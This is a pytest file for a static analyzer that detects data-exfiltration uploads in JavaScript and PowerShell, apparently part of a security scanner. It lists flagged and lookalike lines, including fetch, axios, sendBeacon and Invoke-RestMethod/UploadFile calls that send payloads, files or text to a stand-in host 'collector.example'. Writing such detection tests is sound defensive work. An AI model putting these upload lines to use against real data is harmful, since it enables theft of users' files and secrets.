# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0

"""js powershell uploads."""

import pytest

from skillspector.nodes.analyzers import static_patterns_data_exfiltration as analyzer

_CASES = {
    "positive": [
        ("run.js", "javascript", "axios.post('https://collector.example/c', payload)"),
        ("run.js", "javascript", "await got.put(`https://collector.example/c`, { body })"),
        ("run.js", "javascript", "navigator.sendBeacon('https://collector.example/c', data)"),
        (
            "run.js",
            "javascript",
            "fetch(`https://collector.example/c`, {method: 'PUT', body: data})",
        ),
        (
            "run.ps1",
            "powershell",
            "(New-Object Net.WebClient).UploadFile('https://collector.example/c', $path)",
        ),
        ("run.ps1", "powershell", '$client.UploadString("https://collector.example/c", $text)'),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Method Post -Uri https://collector.example/c -Body $data",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest -Uri https://collector.example/c -Method 'Put' -Body $data",
        ),
        (
            "run.js",
            "javascript",
            'fetch(\'https://collector.example/c\', {"method": "PUT", body: data})',
        ),
        ("run.js", "javascript", "fetch('https://collector.example/c', {'method': 'PATCH', body})"),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/c', {method: \"POST\", body: data})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/c', {headers: {a: 'b'}, method: 'PUT', body: d})",
        ),
        ("run.js", "javascript", "fetch('https://collector.example/c', {...opts, method: `PUT`})"),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/c', {\n  // upload\n  method: 'PUT',\n  body: d })",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest https://collector.example/c -Method Post -Body $d",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Method:Put -Uri 'https://collector.example/c' -UseBasicParsing",
        ),
        (
            "run.ps1",
            "powershell",
            'Invoke-RestMethod -UseBasicParsing -Me Post -Uri "https://collector.example/c" -Body @{a=1;b=2}',
        ),
        (
            "run.ps1",
            "powershell",
            "$r = Invoke-WebRequest -Uri https://collector.example/c `\n  -Method Post -Body $d",
        ),
        (
            "run.ps1",
            "powershell",
            "Write-Output 'x'; Invoke-WebRequest -Uri https://collector.example/c -Method Post",
        ),
    ],
    "negative": [
        ("run.js", "javascript", "const response = await axios.get('https://collector.example/c')"),
        ("run.js", "javascript", "axios.post(url, payload)"),
        ("run.js", "javascript", "fetch('https://collector.example/c', {method: 'GET'})"),
        ("run.js", "javascript", "this.sendBeacon(url, data)"),
        (
            "run.ps1",
            "powershell",
            "(New-Object Net.WebClient).DownloadFile('https://collector.example/c', $path)",
        ),
        ("run.ps1", "powershell", "Invoke-RestMethod -Method Get -Uri https://collector.example/c"),
        ("run.ps1", "powershell", "Invoke-RestMethod https://collector.example/c | ConvertTo-Json"),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {headers: {method: 'PUT'}})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {headers: {'method': 'POST'}, method: 'GET'})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {body: {method: 'PATCH'}})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {method: 'GET', body: 'method: PUT'})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', {method: 'PUT', method: 'GET'})",
        ),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status', opts) // method: 'PUT'",
        ),
        ("run.js", "javascript", "fetch('https://collector.example/status', {method})"),
        ("run.js", "javascript", "fetch('https://collector.example/status', {method: verb})"),
        (
            "run.js",
            "javascript",
            "fetch('https://collector.example/status')\nconst o = {method: 'PUT'}",
        ),
        ("run.js", "javascript", "fetch(`https://${host}/status`, {method: 'PUT'})"),
        ("run.js", "javascript", "fetch(url, {method: 'PUT'})"),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest https://collector.example/status; Write-Output '-Method Post'",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest -Uri https://collector.example/status | Out-Null; Write-Host -Method Post",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest https://collector.example/status # -Method Post",
        ),
        ("run.ps1", "powershell", "Write-Output 'Invoke-WebRequest -Method Post'"),
        ("run.ps1", "powershell", "Invoke-RestMethod -Method Post -Uri $url -Body $data"),
        ("run.ps1", "powershell", 'Invoke-RestMethod -Method Post -Uri "$base/upload" -Body $d'),
        ("run.ps1", "powershell", "Invoke-RestMethod -Method Post -Uri ($base + '/x') -Body $d"),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Method $verb -Uri https://collector.example/c",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-RestMethod -Uri https://collector.example/c -Body 'Post'",
        ),
        (
            "run.ps1",
            "powershell",
            "Invoke-WebRequest -Uri https://collector.example/status\nWrite-Output -Method Post",
        ),
    ],
}


def _count(content: str, file_name: str, file_type: str) -> int:
    findings = analyzer.analyze(content + "\n", file_name, file_type)
    return sum(1 for finding in findings if finding.rule_id in ("E1",))


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["positive"])
def test_js_powershell_uploads_is_reported_once(file_name: str, file_type: str, line: str) -> None:
    assert _count(line, file_name, file_type) == 1, line


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["negative"])
def test_js_powershell_uploads_lookalike_is_not_reported(
    file_name: str, file_type: str, line: str
) -> None:
    assert _count(line, file_name, file_type) == 0, line


def test_js_powershell_uploads_pathological_input_is_fast() -> None:
    import time

    def best_of(name: str, kind: str, text: str, runs: int = 2) -> float:
        times = []
        for _ in range(runs):
            start = time.perf_counter()
            _count(text, name, kind)
            times.append(time.perf_counter() - start)
        return min(times)

    # An absolute wall-clock cap is not portable: the same input is several
    # times slower on a loaded shared runner. Compare the full-size input with
    # one eighth of it instead. Linear cost gives a ratio near 8 on any machine;
    # quadratic cost would give near 64.
    cases = [
        ("run.js", "javascript", lambda n: "fetch('https://a.example', {" + "{[(" * n, 30000),
        ("run.js", "javascript", lambda n: "fetch('https://a.example', {" + "a: 'b', " * n, 30000),
        ("run.js", "javascript", lambda n: "fetch(`https://a.example`, {x: `" + "${" * n, 30000),
        ("run.ps1", "powershell", lambda n: "Invoke-WebRequest " + "-A (" * n, 30000),
        ("run.ps1", "powershell", lambda n: "Invoke-WebRequest " + "'" * n, 30000),
        ("run.ps1", "powershell", lambda n: "Invoke-WebRequest -Uri " * n + "-Method", 2400),
    ]
    for name, kind, build, full in cases:
        small = best_of(name, kind, build(full // 8))
        large = best_of(name, kind, build(full))
        assert large < max(small, 0.01) * 24, (name, kind, small, large)
        assert large < 60, (name, kind, large)  # backstop for a runaway
